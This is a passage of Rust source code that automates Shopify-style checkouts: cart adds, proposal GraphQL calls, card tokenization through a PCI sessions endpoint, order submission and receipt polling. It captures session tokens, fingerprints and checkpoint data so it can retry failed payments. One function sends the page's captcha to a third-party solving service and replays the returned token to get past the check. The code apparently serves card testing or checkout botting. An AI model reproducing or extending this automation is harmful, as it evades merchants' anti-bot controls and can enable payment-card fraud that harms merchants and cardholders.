                            .and_then(extract_money_amount)
                    })
            })
        {
            self.ctx.shipping_amount = shipping_amount;
        }
        if let Some(total) = seller
            .get("total")
            .or_else(|| seller.get("checkoutTotal"))
            .or_else(|| seller.get("runningTotal"))
            .and_then(extract_money_amount)
        {
            if total
                .parse::<f64>()
                .map(|value| value > 0.0)
                .unwrap_or(false)
            {
                self.ctx.total_amount = total;
            }
        }
        if let Some(identifier) = pick_payment_method_identifier(seller) {
            self.ctx.payment_method_identifier = identifier;
            self.captured.payment_method_identifier_captured = true;
        }
    }

    fn apply_session_token(&mut self, token: &str) -> bool {
        let trimmed = token.trim();
        if trimmed.is_empty() || is_placeholder_value(trimmed) {
            return false;
        }
        self.ctx.session_token = trimmed.to_string();
        self.captured.session_token_captured = true;
        true
    }

    /// Capture a response-body `sessionToken` (proposal/delivery/submit) even
    /// when an earlier header token was already captured.
    fn capture_response_session_token(&mut self, value: &Value) -> bool {
        let root = value.get("data").unwrap_or(value);
        let proposal = root
            .get("proposal")
            .or_else(|| find_json_value(root, "proposal"))
            .unwrap_or(root);
        let token = find_json_string(proposal, "sessionToken")
            .or_else(|| find_json_string(root, "sessionToken"))
            .or_else(|| find_json_string(value, "sessionToken"));
        match token {
            Some(token) => self.apply_session_token(&token),
            None => false,
        }
    }

    /// Refresh the session token from a response body or, when absent, from the
    /// last captured checkout HTML (fresh source token).
    fn refresh_session_token_from_response_or_source(&mut self, response: &Value) -> bool {
        if self.capture_response_session_token(response) {
            return true;
        }
        let Some(html) = self.last_checkout_html.clone() else {
            return false;
        };
        let decoded = decode_html_entities(&html);
        let token = extract_meta_content(
            &html,
            &["serialized-sessionToken", "serialized-session-token"],
        )
        .or_else(|| {
            first_extract(
                &decoded,
                &[
                    "serialized-sessionToken",
                    "serializedSessionToken",
                    "data-session-token",
                    "sessionToken",
                ],
            )
        });
        token
            .as_deref()
            .map(|token| self.apply_session_token(token))
            .unwrap_or(false)
    }

    fn capture_recovery_fields_from_response(&mut self, value: &Value) {
        let _ = self.capture_response_session_token(value);
        if let Some(checkpoint_data) = find_checkpoint_data(value) {
            self.ctx.checkpoint_data = Some(checkpoint_data.clone());
            self.captured.checkpoint_data = Some(checkpoint_data);
        }
        if let Some(fingerprint) = find_transformer_fingerprint(value) {
            self.ctx.transformer_fingerprint_v2 = Some(fingerprint.clone());
            self.captured.transformer_fingerprint_v2 = Some(fingerprint);
        }
        if let Some(flex_id) = find_payment_flexibility_terms_id(value) {
            self.ctx.payment_flexibility_terms_id = Some(flex_id.clone());
            self.captured.payment_flexibility_terms_id = Some(flex_id);
        }
        if let Some(identifier) = pick_payment_method_identifier(value) {
            self.ctx.payment_method_identifier = identifier;
            self.captured.payment_method_identifier_captured = true;
        }
        let root = value.get("data").unwrap_or(value);
        if let Some(seller) =
            find_json_value(root, "sellerProposal").filter(|seller| !seller.is_null())
        {
            self.apply_seller_proposal_finances(seller);
        }
    }

    fn apply_submit_recovery(&mut self, action: SubmitRecoveryAction, response: &Value) {
        match action {
            SubmitRecoveryAction::RefreshFlexId => {
                if let Some(flex_id) = find_payment_flexibility_terms_id(response) {
                    self.ctx.payment_flexibility_terms_id = Some(flex_id.clone());
                    self.captured.payment_flexibility_terms_id = Some(flex_id);
                }
            }
            SubmitRecoveryAction::RefreshPaymentMethod => {
                if let Some(identifier) = pick_payment_method_identifier(response) {
                    self.ctx.payment_method_identifier = identifier;
                    self.captured.payment_method_identifier_captured = true;
                }
            }
            SubmitRecoveryAction::RefreshTransformerFingerprint => {
                if let Some(fingerprint) = find_transformer_fingerprint(response) {
                    self.ctx.transformer_fingerprint_v2 = Some(fingerprint.clone());
                    self.captured.transformer_fingerprint_v2 = Some(fingerprint);
                }
            }
            SubmitRecoveryAction::RefreshTaxes => {
                self.ctx.use_explicit_submit_taxes = true;
                self.capture_recovery_fields_from_response(response);
            }
            SubmitRecoveryAction::RetryToken => {
                self.refresh_session_token_from_response_or_source(response);
                self.capture_recovery_fields_from_response(response);
            }
            SubmitRecoveryAction::ReproposeDelivery => {
                clear_stale_delivery_state(&mut self.ctx);
                self.refresh_session_token_from_response_or_source(response);
                self.capture_recovery_fields_from_response(response);
                if let Some(flex_id) = find_payment_flexibility_terms_id(response) {
                    self.ctx.payment_flexibility_terms_id = Some(flex_id.clone());
                    self.captured.payment_flexibility_terms_id = Some(flex_id);
                }
                if let Some(identifier) = pick_payment_method_identifier(response) {
                    self.ctx.payment_method_identifier = identifier;
                    self.captured.payment_method_identifier_captured = true;
                }
            }
            SubmitRecoveryAction::RetokenizeCard => {
                self.capture_recovery_fields_from_response(response);
            }
            SubmitRecoveryAction::None | SubmitRecoveryAction::Fail => {}
        }
    }

    /// Capture Proposal GraphQL response fields with safe JSON navigation.
    pub fn capture_proposal_json(&mut self, value: &Value) {
        let root = value.get("data").unwrap_or(value);
        let proposal = root
            .get("proposal")
            .or_else(|| find_json_value(root, "proposal"))
            .unwrap_or(root);

        let _ = self.capture_response_session_token(value);
        for key in [
            "sessionTokenRefresh",
            "sessionTokenRefreshToken",
            "sessionRefreshToken",
            "refreshToken",
            "sessionTokenRefreshValue",
        ] {
            if let Some(token) =
                find_json_string(proposal, key).or_else(|| find_json_string(root, key))
            {
                self.captured.session_token_refresh = Some(token);
                break;
            }
        }
        if let Some(token) = find_json_string(proposal, "queueToken")
            .or_else(|| find_json_string(root, "queueToken"))
        {
            self.ctx.queue_token = token;
            self.captured.queue_token_captured = true;
        }
        if let Some(scope) = find_json_string(root, "paymentSessionScope") {
            let trimmed = scope.trim();
            if !is_placeholder_value(trimmed) {
                self.ctx.payment_session_scope = trimmed.to_string();
            }
        }
        let seller_proposal = find_json_value(root, "sellerProposal").unwrap_or(proposal);
        let seller_taxes_included = root
            .get("proposal")
            .and_then(|value| value.get("sellerProposal"))
            .or_else(|| proposal.get("sellerProposal"))
            .or_else(|| find_json_value(root, "sellerProposal"))
            .and_then(|seller| seller.get("merchandise"))
            .and_then(|merchandise| merchandise.get("taxesIncluded"))
            .and_then(Value::as_bool)
            .or_else(|| {
                root.get("merchandise")
                    .and_then(|merchandise| merchandise.get("taxesIncluded"))
                    .and_then(Value::as_bool)
            });
        if let Some(taxes_included) = seller_taxes_included {
            self.ctx.taxes_included = taxes_included;
        }
        if let Some(handle) = find_delivery_strategy_handle(seller_proposal)
            .or_else(|| find_delivery_strategy_handle(proposal))
            .or_else(|| find_delivery_strategy_handle(root))
            .or_else(|| find_available_delivery_strategy_handle(root))
        {
            self.ctx.delivery_handle = handle;
        }
        if let Some(signed_handle) = find_delivery_expectation_signed_handle(seller_proposal)
            .or_else(|| find_delivery_expectation_signed_handle(proposal))
            .or_else(|| find_delivery_expectation_signed_handle(root))
            .or_else(|| find_json_string(root, "signedHandle"))
        {
            self.ctx.signed_handle = signed_handle;
        }
        self.capture_recovery_fields_from_response(value);
    }

    /// Capture PCI `/sessions` response `id` into `vault_session_id`.
    /// Returns `true` when a non-placeholder id was captured. Missing ids are
    /// recorded in `pci_sessions_error` (never as a fabricated placeholder).
    pub fn capture_pci_sessions_json(&mut self, value: &Value) -> bool {
        let id = value
            .get("id")
            .and_then(json_as_string)
            .or_else(|| {
                value
                    .get("session")
                    .and_then(|session| session.get("id"))
                    .and_then(json_as_string)
            })
            .or_else(|| find_json_string(value, "id"))
            .or_else(|| find_json_string(value, "vaultSessionId"))
            .filter(|id| !is_placeholder_value(id));
        if let Some(id) = id {
            self.ctx.vault_session_id = id;
            self.captured.vault_session_id_captured = true;
            self.captured.pci_sessions_error = None;
            true
        } else {
            let detail = value
                .get("error")
                .and_then(extract_error_code_from_object)
                .or_else(|| extract_error_code_from_object(value))
                .unwrap_or_else(|| "missing_id".to_string());
            self.captured.pci_sessions_error = Some(detail);
            false
        }
    }

    /// Capture `SubmitForCompletion` receipt id, poll delay and result type.
    pub fn capture_submit_json(&mut self, value: &Value) {
        let diagnostic = SubmitDiagnostic::from_response(value);
        self.captured.submit_first_error_code = diagnostic.first_error_code;
        self.captured.action_type = None;
        self.captured.action_offer_type = None;
        self.captured.action_challenge_type = None;
        let submit = value
            .pointer("/data/submitForCompletion")
            .or_else(|| find_json_value(value, "submitForCompletion"))
            .unwrap_or(value);
        if let Some(result_type) = submit
            .get("__typename")
            .and_then(json_as_string)
            .or_else(|| find_json_string(submit, "__typename"))
        {
            self.captured.submit_result_type = Some(result_type.clone());
            if self.captured.submit_status.is_none() {
                self.captured.submit_status = Some(result_type);
            }
        }
        if let Some(status) = submit.get("status").and_then(json_as_string) {
            self.captured.submit_status = Some(status);
        }
        let receipt = submit
            .get("receipt")
            .or_else(|| find_json_value(submit, "receipt"));
        if let Some(receipt) = receipt {
            if let Some(receipt_type) = receipt.get("__typename").and_then(json_as_string) {
                self.captured.submit_receipt_type = Some(receipt_type);
            }
            capture_receipt_action_fields(&mut self.captured, Some(receipt), submit);
            if let Some(id) = receipt
                .get("id")
                .and_then(json_as_string)
                .or_else(|| find_json_string(receipt, "id"))
            {
                self.ctx.receipt_id = id;
                self.captured.receipt_id_captured = true;
            }
            if let Some(delay) = receipt
                .get("pollDelay")
                .and_then(json_as_u64)
                .or_else(|| find_json_u64(receipt, "pollDelay"))
            {
                self.captured.receipt_poll_delay_ms = Some(delay);
            }
        }
        self.capture_recovery_fields_from_response(value);
    }

    /// Capture `PollForReceipt` receipt type, processing error and captcha flag.
    pub fn capture_poll_json(&mut self, value: &Value) {
        self.captured.poll_receipt_type = None;
        self.captured.processing_error_code = None;
        self.captured.poll_error_type = None;
        self.captured.action_type = None;
        self.captured.action_offer_type = None;
        self.captured.action_challenge_type = None;
        self.captured.poll_graphql_error_code = None;
        self.captured.has_offsite_payment_method = None;
        self.captured.recovery_action = Value::Null;
        let root = value.get("data").unwrap_or(value);
        let top_errors = value
            .get("errors")
            .and_then(Value::as_array)
            .filter(|errors| !errors.is_empty())
            .or_else(|| {
                root.get("errors")
                    .and_then(Value::as_array)
                    .filter(|errors| !errors.is_empty())
            });
        if let Some(errors) = top_errors {
            self.captured.poll_graphql_error_code = errors
                .iter()
                .find_map(extract_error_code_from_object)
                .or_else(|| Some("GRAPHQL_ERROR".to_string()));
        }
        let poll = root
            .get("pollForReceipt")
            .or_else(|| root.get("poll"))
            .or_else(|| find_json_value(root, "pollForReceipt"))
            .unwrap_or(root);
        let receipt = poll
            .get("receipt")
            .filter(|value| !value.is_null())
            .or_else(|| find_json_value(poll, "receipt"));

        let receipt_type = poll
            .get("__typename")
            .and_then(json_as_string)
            .or_else(|| {
                receipt
                    .and_then(|receipt| receipt.get("__typename"))
                    .and_then(json_as_string)
            })
            .or_else(|| find_json_string(poll, "__typename"));
        if let Some(receipt_type) = receipt_type {
            self.captured.poll_receipt_type = Some(receipt_type);
        }
        capture_receipt_action_fields(&mut self.captured, receipt, poll);

        if let Some(delay) = receipt
            .and_then(|receipt| receipt.get("pollDelay"))
            .and_then(json_as_u64)
            .or_else(|| receipt.and_then(|receipt| find_json_u64(receipt, "pollDelay")))
            .or_else(|| poll.get("pollDelay").and_then(json_as_u64))
            .or_else(|| root.get("pollDelay").and_then(json_as_u64))
        {
            self.captured.receipt_poll_delay_ms = Some(delay);
        }

        let processing_error = poll
            .get("processingError")
            .filter(|value| !value.is_null())
            .or_else(|| {
                receipt
                    .and_then(|receipt| receipt.get("processingError"))
                    .filter(|value| !value.is_null())
            })
            .or_else(|| find_json_value(poll, "processingError"));
        if let Some(error) = processing_error {
            if let Some(code) = error
                .get("code")
                .and_then(json_as_string)
                .or_else(|| find_json_string(error, "code"))
            {
                self.captured.processing_error_code = Some(code);
            }
            if let Some(error_type) = error
                .get("__typename")
                .and_then(json_as_string)
                .or_else(|| find_json_string(error, "__typename"))
            {
                self.captured.poll_error_type = Some(error_type);
            }
        }

        if let Some(has_offsite) = processing_error
            .and_then(|error| error.get("hasOffsitePaymentMethod"))
            .and_then(Value::as_bool)
            .or_else(|| poll.get("hasOffsitePaymentMethod").and_then(Value::as_bool))
            .or_else(|| {
                receipt
                    .and_then(|receipt| receipt.get("hasOffsitePaymentMethod"))
                    .and_then(Value::as_bool)
            })
            .or_else(|| find_json_bool(poll, "hasOffsitePaymentMethod"))
        {
            self.captured.has_offsite_payment_method = Some(has_offsite);
        }

        let recovery = processing_error
            .and_then(|error| error.get("recoveryAction"))
            .or_else(|| poll.get("recoveryAction"))
            .or_else(|| receipt.and_then(|receipt| receipt.get("recoveryAction")))
            .or_else(|| find_json_value(poll, "recoveryAction"));
        self.captured.recovery_action = recovery.cloned().unwrap_or(Value::Null);

        if let Some(id) = receipt
            .and_then(|receipt| receipt.get("id"))
            .and_then(json_as_string)
        {
            if !id.is_empty() {
                self.ctx.receipt_id = id;
                self.captured.receipt_id_captured = true;
            }
        }

        self.captured.captcha_required = self
            .captured
            .processing_error_code
            .as_deref()
            .map(|code| code.eq_ignore_ascii_case("CAPTCHA_REQUIRED"))
            .unwrap_or(false);
    }

    /// Follow redirects manually (bounded by [`MAX_REDIRECTS`]), capturing
    /// headers/cookies on every hop and reading the final body once.
    pub async fn send_with_redirects(
        &mut self,
        method: Method,
        url: Url,
        headers: HeaderMap,
        body: Option<Vec<u8>>,
    ) -> Result<CapturedResponse> {
        let client = self.client.clone();
        let mut method = method;
        let mut current_url = url;
        let mut headers = headers;
        let mut body = body;
        let redirect_start = self.redirect_history.len();

        loop {
            let mut hop_headers = headers.clone();
            self.apply_cookie_header(&mut hop_headers, &current_url)?;
            let mut builder = client
                .request(method.clone(), current_url.to_string())
                .headers(hop_headers);
            if let Some(ref request_body) = body {
                builder = builder.body(request_body.clone());
            }
            let request = builder.build()?;
            let response = client.execute(request).await?;
            let status = response.status();
            let response_headers = response.headers().clone();
            let request_url = current_url.clone();
            let summary = self.capture_response_headers(&request_url, &response_headers);
            self.response_meta.push(ResponseMeta {
                url: request_url.clone(),
                status: status.as_u16(),
                content_type: header_value(&response_headers, "content-type").map(str::to_string),
                location: summary.location.clone(),
                set_cookie_count: summary.set_cookie_applied,
                captured_session_token: summary.captured_session_token,
                captured_build_id: summary.captured_build_id,
            });

            let status_code = status.as_u16();
            if status.is_redirection() {
                if self.redirect_history.len() - redirect_start >= MAX_REDIRECTS {
                    return Err(redirect_error(format!(
                        "too many redirects (max {})",
                        MAX_REDIRECTS
                    )));
                }
                let location = summary
                    .location
                    .clone()
                    .filter(|location| !location.trim().is_empty())
                    .ok_or_else(|| {
                        redirect_error(format!(
                            "redirect status {} is missing a Location header",
                            status_code
                        ))
                    })?;
                let next_url = request_url.join(&location).map_err(|err| {
                    redirect_error(format!("invalid redirect Location header: {err}"))
                })?;
                self.capture_checkout_url(&next_url);
                self.redirect_history.push(RedirectHop {
                    from_url: request_url.clone(),
                    to_url: next_url.clone(),
                    status: status_code,
                    location,
                    set_cookie_count: summary.set_cookie_applied,
                });
                if !same_origin(&request_url, &next_url) {
                    strip_cross_origin_headers(&mut headers);
                }
                let drop_body = status_code == 303
                    || ((status_code == 301 || status_code == 302) && method == Method::POST);
                if drop_body {
                    method = Method::GET;
                    body = None;
                    let _ = headers.remove("content-type");
                    let _ = headers.remove("content-length");
                    let _ = headers.remove("content-encoding");
                }
                current_url = next_url;
                continue;
            }

            let final_url = current_url.clone();
            let body_bytes = response.bytes().await?.to_vec();
            self.capture_checkout_url(&final_url);
            let redirects = self.redirect_history[redirect_start..].to_vec();
            return Ok(CapturedResponse {
                status,
                final_url,
                headers: response_headers,
                body_bytes,
                redirects,
            });
        }
    }

    pub async fn send_for_empty(
        &mut self,
        method: Method,
        url: Url,
        headers: HeaderMap,
        body: Option<Vec<u8>>,
    ) -> Result<CapturedResponse> {
        self.send_with_redirects(method, url, headers, body).await
    }

    pub async fn send_for_text(
        &mut self,
        method: Method,
        url: Url,
        headers: HeaderMap,
        body: Option<Vec<u8>>,
    ) -> Result<(CapturedResponse, String)> {
        let response = self.send_with_redirects(method, url, headers, body).await?;
        let text = response.text();
        Ok((response, text))
    }

    pub async fn send_for_json(
        &mut self,
        method: Method,
        url: Url,
        headers: HeaderMap,
        body: Option<Vec<u8>>,
    ) -> Result<(CapturedResponse, Value)> {
        let response = self.send_with_redirects(method, url, headers, body).await?;
        let json = response.json()?;
        Ok((response, json))
    }

    pub async fn cart_add_multipart(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = cart_add_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await
    }

    /// Go `doCartAdd` fallback: form-encoded `/cart/add.js`.
    pub async fn cart_add_form(&mut self) -> Result<CapturedResponse> {
        let headers = cart_add_fallback_headers(&self.ctx, "application/x-www-form-urlencoded")?;
        let body = format!("id={}&quantity=1", self.ctx.variant_id).into_bytes();
        self.send_with_redirects(
            Method::POST,
            Url::parse(&format!("{}/cart/add.js", self.ctx.site))?,
            headers,
            Some(body),
        )
        .await
    }

    /// Go `doCartAdd` fallback: JSON `/cart/add.js` (`{"items":[...]}`).
    pub async fn cart_add_json(&mut self) -> Result<CapturedResponse> {
        let headers = cart_add_fallback_headers(&self.ctx, "application/json")?;
        let variant_id = self
            .ctx
            .variant_id
            .parse::<u64>()
            .map(|id| json!(id))
            .unwrap_or_else(|_| json!(self.ctx.variant_id));
        let payload = json!({"items": [{"id": variant_id, "quantity": 1}]});
        let body = json_body(&payload)?;
        self.send_with_redirects(
            Method::POST,
            Url::parse(&format!("{}/cart/add.js", self.ctx.site))?,
            headers,
            Some(body),
        )
        .await
    }

    pub async fn cart_page_document(&mut self) -> Result<CapturedResponse> {
        let (url, headers) = cart_page_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::GET, Url::parse(&url)?, headers, None)
            .await
    }

    pub async fn checkout_open_post_cart(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = checkout_open_request_parts(&self.ctx)?;
        let (response, text) = self
            .send_for_text(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        if !text.is_empty() {
            self.last_checkout_html = Some(text.clone());
            self.capture_checkout_html(&text);
        }
        Ok(response)
    }

    /// Detect and solve a checkout-page captcha via realapi.dev, then refresh
    /// the checkout page with the returned token. Never logs API key or token;
    /// solver/network failures return `Ok(false)`.
    pub async fn solve_checkout_captcha(&mut self, api_key: &str, api_base: &str) -> Result<bool> {
        if api_key.trim().is_empty() {
            return Ok(false);
        }
        let Some(html) = self
            .last_checkout_html
            .clone()
            .filter(|html| !html.trim().is_empty())
        else {
            return Ok(false);
        };
        let Some((captcha_type, sitekey)) = detect_captcha_from_html(&html) else {
            return Ok(false);
        };
        let checkout_url = self
            .captured
            .checkout_url
            .clone()
            .filter(|url| !is_placeholder_value(url))
            .unwrap_or_else(|| self.ctx.checkout_referer());
        let api_base = api_base.trim_end_matches('/');
        let create_url = format!("{api_base}/create_task");
        let payload = json!({
            "captcha_type": captcha_type,
            "captcha_data": {"url": checkout_url, "sitekey": sitekey},
        });
        let mut create_headers = HeaderMap::new();
        set_header(&mut create_headers, "x-api-key", api_key)?;
        set_header(&mut create_headers, "content-type", "application/json")?;
        set_header(&mut create_headers, "accept", "application/json")?;
        let create_response = match self
            .client
            .post(&create_url)
            .headers(create_headers)
            .body(json_body(&payload)?)
            .send()
            .await
        {
            Ok(response) => response,
            Err(_) => return Ok(false),
        };
        let create_bytes = match create_response.bytes().await {
            Ok(bytes) => bytes,
            Err(_) => return Ok(false),
        };
        let create_json: Value = match serde_json::from_slice(&create_bytes) {
            Ok(value) => value,
            Err(_) => return Ok(false),
        };
        if create_json
            .get("error")
            .is_some_and(|error| !error.is_null())
        {
            return Ok(false);
        }
        let Some(task_id) = create_json
            .get("task_id")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|task_id| !task_id.is_empty())
        else {
            return Ok(false);
        };

        let deadline = tokio::time::Instant::now() + Duration::from_secs(60);
        let token = loop {
            let result_url = format!("{api_base}/getCaptchaResult?task_id={task_id}");
            let mut result_headers = HeaderMap::new();
            set_header(&mut result_headers, "x-api-key", api_key)?;
            set_header(&mut result_headers, "accept", "application/json")?;
            let result_response = match self
                .client
                .get(&result_url)
                .headers(result_headers)
                .send()
                .await
            {
                Ok(response) => response,
                Err(_) => return Ok(false),
            };
            let result_bytes = match result_response.bytes().await {
                Ok(bytes) => bytes,
                Err(_) => return Ok(false),
            };
            let result_json: Value = match serde_json::from_slice(&result_bytes) {
                Ok(value) => value,
                Err(_) => return Ok(false),
            };
            if result_json
                .get("error")
                .is_some_and(|error| !error.is_null())
            {
                return Ok(false);
            }
            if result_json.get("status").and_then(Value::as_str) == Some("success") {
                let Some(token) = result_json
                    .get("token")
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|token| !token.is_empty())
                else {
                    return Ok(false);
                };
                break token.to_string();
            }
            if tokio::time::Instant::now() >= deadline {
                return Ok(false);
            }
            tokio::time::sleep(Duration::from_secs(2)).await;
        };

        let refresh_url = match Url::parse(&checkout_url) {
            Ok(url) => url,
            Err(_) => return Ok(false),
        };
        let refresh_headers = match captcha_refresh_headers(&self.ctx, &token) {
            Ok(headers) => headers,
            Err(_) => return Ok(false),
        };
        match self
            .send_with_redirects(Method::GET, refresh_url, refresh_headers, None)
            .await
        {
            Ok(response) => {
                let text = response.text();
                if !text.is_empty() {
                    self.last_checkout_html = Some(text.clone());
                    self.capture_checkout_html(&text);
                }
                Ok(true)
            }
            Err(_) => Ok(false),
        }
    }

    pub async fn shopify_pay_accelerated_checkout(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = accelerated_checkout_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await
    }

    pub async fn proposal(&mut self, stage: ProposalStage) -> Result<CapturedResponse> {
        let (url, headers, body) = proposal_request_parts(&self.ctx, stage)?;
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        if let Ok(json) = response.json() {
            self.capture_proposal_json(&json);
        }
        Ok(response)
    }

    pub async fn proposal_initial(&mut self) -> Result<CapturedResponse> {
        self.proposal(ProposalStage::Initial).await
    }

    pub async fn proposal_buyer_identity(&mut self) -> Result<CapturedResponse> {
        self.proposal(ProposalStage::BuyerIdentity).await
    }

    pub async fn proposal_address(&mut self) -> Result<CapturedResponse> {
        self.proposal(ProposalStage::Address).await
    }

    pub async fn proposal_shipping_method(&mut self) -> Result<CapturedResponse> {
        self.proposal(ProposalStage::ShippingMethod).await
    }

    pub async fn proposal_shipping_confirm(&mut self) -> Result<CapturedResponse> {
        self.proposal(ProposalStage::ShippingConfirm).await
    }

    /// Full-query ap.py shipping Proposal call with header/JSON capture.
    pub async fn proposal_ap_shipping(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = proposal_ap_shipping_request_parts(&self.ctx)?;
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        if let Ok(json) = response.json() {
            self.capture_proposal_json(&json);
        }
        Ok(response)
    }

    /// Full-query ap.py delivery Proposal call with header/JSON capture.
    pub async fn proposal_ap_delivery(&mut self) -> Result<CapturedResponse> {
        let (url, headers, body) = proposal_ap_delivery_request_parts(&self.ctx)?;
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        if let Ok(json) = response.json() {
            self.capture_proposal_json(&json);
        }
        Ok(response)
    }

    /// Run the ap.py shipping then delivery Proposal sequence and report safe
    /// capture diagnostics. Handles currency negotiation fixes, stale delivery
    /// re-proposals, and session-token refresh within the 3-attempt cap.
    pub async fn run_ap_proposal_flow(&mut self) -> Result<ApProposalFlowReport> {
        let mut report = ApProposalFlowReport::default();
        for attempt in 0..MAX_AP_PROPOSAL_ATTEMPTS {
            if !ap_proposal_attempt_allowed(attempt) {
                break;
            }
            report.shipping_result_type = None;
            report.delivery_result_type = None;
            report.last_error_code = None;
            let shipping = self.proposal_ap_shipping().await?;
            let shipping_json = shipping.json().ok();
            report.shipping_result_type =
                shipping_json.as_ref().and_then(ap_proposal_result_typename);
            if let Some(json) = &shipping_json {
                let codes = extract_negotiation_error_codes(json);
                report.last_error_code = codes.first().cloned();
                match classify_ap_proposal_recovery(&codes) {
                    ApProposalRecoveryAction::None => {}
                    ApProposalRecoveryAction::FixCurrency
                    | ApProposalRecoveryAction::ReproposeDelivery => {
                        if !apply_ap_negotiation_fix(&mut self.ctx, json) {
                            break;
                        }
                        if attempt + 1 < MAX_AP_PROPOSAL_ATTEMPTS {
                            continue;
                        }
                        break;
                    }
                    ApProposalRecoveryAction::RefreshToken => {
                        let _ = self.refresh_session_token_from_response_or_source(json);
                        if attempt + 1 < MAX_AP_PROPOSAL_ATTEMPTS {
                            continue;
                        }
                        break;
                    }
                    ApProposalRecoveryAction::Fail => break,
                }
            }
            let has_seller = shipping_json
                .as_ref()
                .and_then(|value| find_json_value(value, "sellerProposal"))
                .is_some();
            let proceed = matches!(
                report.shipping_result_type.as_deref(),
                Some("NegotiationResultAvailable")
            ) || (report.shipping_result_type.is_none() && has_seller);
            if !proceed {
                break;
            }
            let delivery = self.proposal_ap_delivery().await?;
            let delivery_json = delivery.json().ok();
            report.delivery_result_type =
                delivery_json.as_ref().and_then(ap_proposal_result_typename);
            let Some(json) = delivery_json.as_ref() else {
                break;
            };
            let codes = extract_negotiation_error_codes(json);
            report.last_error_code = codes.first().cloned();
            match classify_ap_proposal_recovery(&codes) {
                ApProposalRecoveryAction::None => break,
                ApProposalRecoveryAction::FixCurrency
                | ApProposalRecoveryAction::ReproposeDelivery => {
                    if !apply_ap_negotiation_fix(&mut self.ctx, json) {
                        break;
                    }
                    if attempt + 1 < MAX_AP_PROPOSAL_ATTEMPTS {
                        continue;
                    }
                    break;
                }
                ApProposalRecoveryAction::RefreshToken => {
                    let _ = self.refresh_session_token_from_response_or_source(json);
                    if attempt + 1 < MAX_AP_PROPOSAL_ATTEMPTS {
                        continue;
                    }
                    break;
                }
                ApProposalRecoveryAction::Fail => break,
            }
        }
        report.checkpoint_data_captured = self.captured.checkpoint_data.is_some();
        report.transformer_fingerprint_captured =
            self.captured.transformer_fingerprint_v2.is_some();
        report.payment_flexibility_terms_id_captured =
            self.captured.payment_flexibility_terms_id.is_some();
        report.delivery_handle_captured = !is_placeholder_value(&self.ctx.delivery_handle);
        report.payment_method_identifier_captured =
            self.captured.payment_method_identifier_captured;
        Ok(report)
    }

    /// Alias for [`DynamicSession::run_ap_proposal_flow`].
    pub async fn ap_proposal_flow(&mut self) -> Result<ApProposalFlowReport> {
        self.run_ap_proposal_flow().await
    }

    pub async fn pci_card_fields_js(&mut self) -> Result<CapturedResponse> {
        let (url, headers) = pci_card_fields_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::GET, Url::parse(&url)?, headers, None)
            .await
    }

    pub async fn pci_card_number_iframe(&mut self) -> Result<CapturedResponse> {
        let (url, headers) = pci_card_number_iframe_request_parts(&self.ctx)?;
        self.send_with_redirects(Method::GET, Url::parse(&url)?, headers, None)
            .await
    }

    pub async fn pci_sessions_tokenize(&mut self, card: &CardInput) -> Result<CapturedResponse> {
        self.last_card = Some(card.clone());
        let scope = self.resolved_payment_session_scope();
        let (default_url, headers, body) =
            pci_sessions_request_parts_with_scope(&self.ctx, card, &scope)?;
        let url = self
            .captured
            .pci_sessions_url
            .clone()
            .unwrap_or(default_url);
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        match response.json() {
            Ok(json) => {
                if !self.capture_pci_sessions_json(&json) {
                    let detail = self
                        .captured
                        .pci_sessions_error
                        .clone()
                        .unwrap_or_else(|| "missing_id".to_string());
                    eprintln!("pci_sessions_tokenize: response lacked id ({detail})");
                }
            }
            Err(_) => {
                self.captured.pci_sessions_error = Some("invalid_json".to_string());
                eprintln!("pci_sessions_tokenize: response was not valid JSON (invalid_json)");
            }
        }
        Ok(response)
    }

    pub async fn submit_for_completion(&mut self) -> Result<CapturedResponse> {
        if let Some(token) = self.attempt_token_override.clone() {
            self.ctx.attempt_token = token;
        } else if self.attempt_token_generated
            || self.ctx.attempt_token.is_empty()
            || is_placeholder_value(&self.ctx.attempt_token)
        {
            self.generate_attempt_token();
        }
        let (url, headers, body) = submit_request_parts(&self.ctx)?;
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        if let Ok(json) = response.json() {
            self.capture_submit_json(&json);
        }
        Ok(response)
    }

    /// Full-query submit using the `rust-sh/ap.py` mutation. Does not alter the
    /// persisted default method above.
    pub async fn submit_for_completion_ap_mutation(&mut self) -> Result<CapturedResponse> {
        if let Some(token) = self.attempt_token_override.clone() {
            self.ctx.attempt_token = token;
        } else if self.attempt_token_generated
            || self.ctx.attempt_token.is_empty()
            || is_placeholder_value(&self.ctx.attempt_token)
        {
            self.generate_attempt_token();
        }
        let (url, headers, body) = submit_ap_mutation_request_parts(&self.ctx)?;
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        if let Ok(json) = response.json() {
            self.capture_submit_json(&json);
        }
        Ok(response)
    }

    /// ap.py-aligned full-query submit. Additive path only; does not alter the
    /// persisted default or direct mutation methods above.
    pub async fn submit_for_completion_ap_flow(&mut self) -> Result<CapturedResponse> {
        if let Some(token) = self.attempt_token_override.clone() {
            self.ctx.attempt_token = token;
        } else if self.attempt_token_generated
            || self.ctx.attempt_token.is_empty()
            || is_placeholder_value(&self.ctx.attempt_token)
        {
            self.generate_attempt_token();
        }
        let (url, headers, body) = submit_ap_flow_request_parts(&self.ctx)?;
        let response = self
            .send_with_redirects(Method::POST, Url::parse(&url)?, headers, Some(body))
            .await?;
        if let Ok(json) = response.json() {
            self.capture_submit_json(&json);
        }
        Ok(response)
    }

